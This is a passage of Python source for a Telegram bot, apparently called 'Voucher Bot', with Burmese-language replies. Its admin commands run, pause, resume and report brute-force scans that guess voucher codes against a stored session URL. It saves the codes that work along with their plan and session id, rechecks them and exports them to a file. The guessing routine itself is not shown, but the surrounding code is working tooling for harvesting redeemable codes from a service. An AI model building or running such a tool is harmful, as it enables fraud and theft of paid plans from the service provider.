        self.limited_messages.pop(chat_id, None)

    async def handle_resume_callback(self, call):
        chat_id = call.message.chat.id

        # FIXED: Admin check in callback
        if not self.is_admin(chat_id):
            await self.bot.answer_callback_query(call.id, "❌ No Permission")
            return

        await self.bot.answer_callback_query(call.id)

        if call.data == "resume_scan":
            params = await self.db.get_scan_params(chat_id)
            if not params:
                await self.bot.edit_message_text("Resume လုပ်ရန် scan မရှိပါ။",
                    chat_id=chat_id, message_id=call.message.message_id)
                return
            await self.db.clear_scan_params(chat_id)
            await self.bot.edit_message_text("▶️ ယခင် scan ပြန်စပါပြီ။",
                chat_id=chat_id, message_id=call.message.message_id)
            await self._start_brute_scan(chat_id, params['mode'], params['length'], 
                                        params.get('target'), call.message)
        else:
            params = self.pending_brute.pop(chat_id, None)
            await self.db.clear_scan_params(chat_id)
            if params:
                await self.bot.edit_message_text("🆕 Scan အသစ်စတင်ပါပြီ။",
                    chat_id=chat_id, message_id=call.message.message_id)
                await self._start_brute_scan(chat_id, params['mode'], params['length'],
                                            params.get('target'), call.message)
            else:
                await self.bot.edit_message_text("Command ထပ်မံပေးပို့ပါ။",
                    chat_id=chat_id, message_id=call.message.message_id)

    async def cmd_stop(self, message):
        if not self.is_admin(message.chat.id):
            return
        data = self.scan_tasks.get(message.chat.id)
        if data:
            data.stop = True
            if not data.task.done():
                data.task.cancel()
            await self.bot.reply_to(message, "⏹️ ရပ်ပြီးပါပြီ။ /resume ဖြင့် ဆက်နိုင်သည်။")
        else:
            await self.bot.reply_to(message, "⚠️ ရပ်ရန် scan မရှိပါ။")

    async def cmd_resume(self, message):
        if not self.is_admin(message.chat.id):
            return
        chat_id = message.chat.id
        params = await self.db.get_scan_params(chat_id)
        if not params:
            await self.bot.reply_to(message, "⚠️ ယခင်ရပ်ထားသော scan မရှိပါ။")
            return
        await self.db.clear_scan_params(chat_id)
        await self._start_brute_scan(chat_id, params['mode'], params['length'],
                                    params.get('target'), message)
        await self.bot.reply_to(message, "▶️ ယခင် scan ပြန်စပါပြီ။")

    async def cmd_status(self, message):
        if not self.is_admin(message.chat.id):
            return
        chat_id = message.chat.id
        data = self.scan_tasks.get(chat_id)
        found = len(await self.db.get_success(chat_id))

        if not data or data.task.done():
            await self.bot.reply_to(message, f"⚠️ ရှာဖွေမှု မရှိပါ။\n💎 Found so far: {found}")
            return

        # FIXED: Real-time progress in /status
        progress = self.scan_progress.get(chat_id)
        if progress:
            uptime = int(time.monotonic() - progress['start_time'])
            h, r = divmod(uptime, 3600)
            m, s = divmod(r, 60)
            text = (
                f"📋 Status: Running\n"
                f"🎯 Mode: {BRUTE_MODES.get(str(progress['mode']), {}).get('name', '')}\n"
                f"📏 Length: {progress['length']}\n"
                f"⚡ Speed: {progress['speed']:,.0f}/min\n"
                f"🔍 Checked: {progress['checked']:,}\n"
                f"💎 Found: {progress['found']}"
            )
            if progress.get('target'):
                text += f"\n🏆 Target: {progress['found']}/{progress['target']}"
            text += f"\n⏱ Scan Time: {h}h {m}m {s}s"
            await self.bot.reply_to(message, text)
        else:
            uptime = int(time.monotonic() - self._start_time)
            h, r = divmod(uptime, 3600)
            m, s = divmod(r, 60)
            await self.bot.reply_to(message,
                f"📋 Status: Running\n💎 Found: {found}\n⏱ Uptime: {h}h {m}m {s}s"
            )

    async def cmd_saved(self, message):
        if not self.is_admin(message.chat.id):
            return
        chat_id = message.chat.id
        success = await self.db.get_success(chat_id)
        limited = await self.db.get_limited(chat_id)

        if not success and not limited:
            await self.bot.reply_to(message, "⚠️ ရှာတွေ့ထားသော code မရှိသေးပါ။")
            return

        parts = []
        if success:
            parts.append(f"✅ Success Codes ({len(success)})")
            for item in success:
                parts.append(f"`{item['code']}` – {item.get('plan', 'N/A')}")
        if limited:
            parts.append(f"\n⚠️ Limited Codes ({len(limited)})")
            parts.extend(limited)

        full_text = "\n".join(parts)
        for i in range(0, len(full_text), 4096):
            await self.bot.send_message(chat_id, full_text[i:i+4096], parse_mode="Markdown")

    async def cmd_delete_saved(self, message):
        if not self.is_admin(message.chat.id):
            return
        chat_id = message.chat.id
        count = len(await self.db.get_success(chat_id)) + len(await self.db.get_limited(chat_id))
        await self.db.clear_results(chat_id)
        self.success_messages.pop(chat_id, None)
        self.limited_messages.pop(chat_id, None)
        await self.bot.reply_to(message, f"✅ Code {count} ခု ဖျက်ပြီးပါပြီ။")

    async def cmd_clear_limited(self, message):
        if not self.is_admin(message.chat.id):
            return
        chat_id = message.chat.id
        count = len(await self.db.get_limited(chat_id))
        await self.db.clear_limited_only(chat_id)
        self.limited_messages.pop(chat_id, None)
        await self.bot.reply_to(message, f"✅ Limited codes {count} ခု ဖျက်ပြီးပါပြီ။")

    async def cmd_notify(self, message):
        if not self.is_admin(message.chat.id):
            return
        chat_id = message.chat.id
        current = await self.db.get_notify(chat_id)
        await self.db.set_notify(chat_id, not current)
        status = "ON ✅" if not current else "OFF ❌"
        await self.bot.reply_to(message, f"📢 Notification: {status}")

    async def cmd_recheck(self, message):
        if not self.is_admin(message.chat.id):
            return
        chat_id = message.chat.id
        session_url = await self.db.get_session(chat_id)
        if not session_url:
            await self.bot.reply_to(message, "❌ /setup ဖြင့် Session URL ထည့်ပါ။")
            return

        success = await self.db.get_success(chat_id)
        if not success:
            await self.bot.reply_to(message, "⚠️ Recheck လုပ်ရန် success code မရှိပါ။")
            return

        await self.bot.reply_to(message, "⏳ Success codes ပြန်စစ်ဆေးနေပါသည်...")
        new_success = []

        for item in success:
            if self._shutdown_event.is_set():
                break
            # FIXED: recheck=True to prevent DB write during recheck
            recode = await self.checker.check_code(session_url, item["code"], chat_id, recheck=True)
            if recode:
                new_success.append(recode)  # Use new result with fresh session_id/plan

        # Update DB with still-valid codes (using fresh data)
        await self.db.clear_results(chat_id)
        for item in new_success:
            await self.db.add_success(chat_id, item['code'], item.get('session_id', ''), item.get('plan', 'N/A'))

        if new_success:
            await self.bot.reply_to(message, f"✅ Recheck ပြီး {len(new_success)} ခု ကျန်ပါသည်။")
        else:
            await self.bot.reply_to(message, "Recheck ပြီးပါပြီ။ Success code တစ်ခုမျှ မကျန်ပါ။")

    async def cmd_export(self, message):
        if not self.is_admin(message.chat.id):
            return
        chat_id = message.chat.id
        success = await self.db.get_success(chat_id)
        limited = await self.db.get_limited(chat_id)

        if not success and not limited:
            await self.bot.reply_to(message, "⚠️ Export လုပ်ရန် code မရှိပါ။")
            return

        lines = ["=== Voucher Bot Export ===", f"Date: {datetime.now().isoformat()}", ""]

        if success:
            lines.append(f"=== Success Codes ({len(success)}) ===")
            for item in success:
                lines.append(f"{item['code']} | Plan: {item.get('plan', 'N/A')} | Session: {item.get('session_id', 'N/A')}")
            lines.append("")

        if limited:
            lines.append(f"=== Limited Codes ({len(limited)}) ===")
            for code in limited:
                lines.append(code)
            lines.append("")

        content = "\n".join(lines)

        # Write to temp file and send
        import tempfile
        with tempfile.NamedTemporaryFile(mode='w', suffix='.txt', delete=False, encoding='utf-8') as f:
            f.write(content)
            temp_path = f.name

        try:
            with open(temp_path, 'rb') as f:
                await self.bot.send_document(chat_id, f, caption="📁 Voucher Codes Export", visible_file_name="voucher_codes.txt")
        finally:
            os.unlink(temp_path)

    # ── Web Server & Polling ───────────────────────────────────────────────
    async def handle_web(self, request):
        # FIXED: Health check with JSON
        active_scans = sum(1 for t in self.scan_tasks.values() if not t.task.done())
        uptime = int(time.monotonic() - self._start_time)
        return web.json_response({
            "status": "ok",
            "active_scans": active_scans,
            "uptime_seconds": uptime,
            "version": "2.0"
        })

    async def web_server(self):
        app = web.Application()
        app.router.add_get('/', self.handle_web)
        runner = web.AppRunner(app)
        await runner.setup()
        try:
            site = web.TCPSite(runner, '0.0.0.0', self.config.PORT)
            await site.start()
            logger.info(f"Web server started on port {self.config.PORT}")
        except OSError as e:
            logger.warning(f"Web server could not start: {e}")
        return runner

    async def start_polling(self):
        backoff = 5
        while not self._shutdown_event.is_set():
            try:
                await self.bot.infinity_polling(timeout=20, request_timeout=20)
                return
            except Exception as e:
                logger.warning(f"Polling error: {e}. Retrying in {backoff}s...")
                await asyncio.sleep(backoff)
                backoff = min(backoff * 2, 60)

    async def shutdown(self, sig):
        logger.info(f"Received {sig.name}, shutting down...")
        self._shutdown_event.set()

        # Cancel all scan tasks
        for chat_id, task_data in list(self.scan_tasks.items()):
            task_data.stop = True
            if not task_data.task.done():
                task_data.task.cancel()

        await self.session_mgr.close()

        # Wait briefly for tasks to cancel
        if self.scan_tasks:
            await asyncio.sleep(1)

        logger.info("Shutdown complete.")
        sys.exit(0)

    async def run(self):
        await self.db._init_db()
        await self.session_mgr.initialize()

        # Setup signal handlers
        loop = asyncio.get_event_loop()
        for sig in (signal.SIGINT, signal.SIGTERM):
            loop.add_signal_handler(sig, lambda s=sig: asyncio.create_task(self.shutdown(s)))

        web_runner = await self.web_server()
        logger.info("🚀 Voucher Bot starting...")

        try:
            await self.start_polling()
        finally:
            await self.session_mgr.close()
            if web_runner:
                await web_runner.cleanup()

# ── Main ────────────────────────────────────────────────────────────────────
if __name__ == '__main__':
    config = Config.from_env()
    bot_app = VoucherBot(config)
    asyncio.run(bot_app.run())
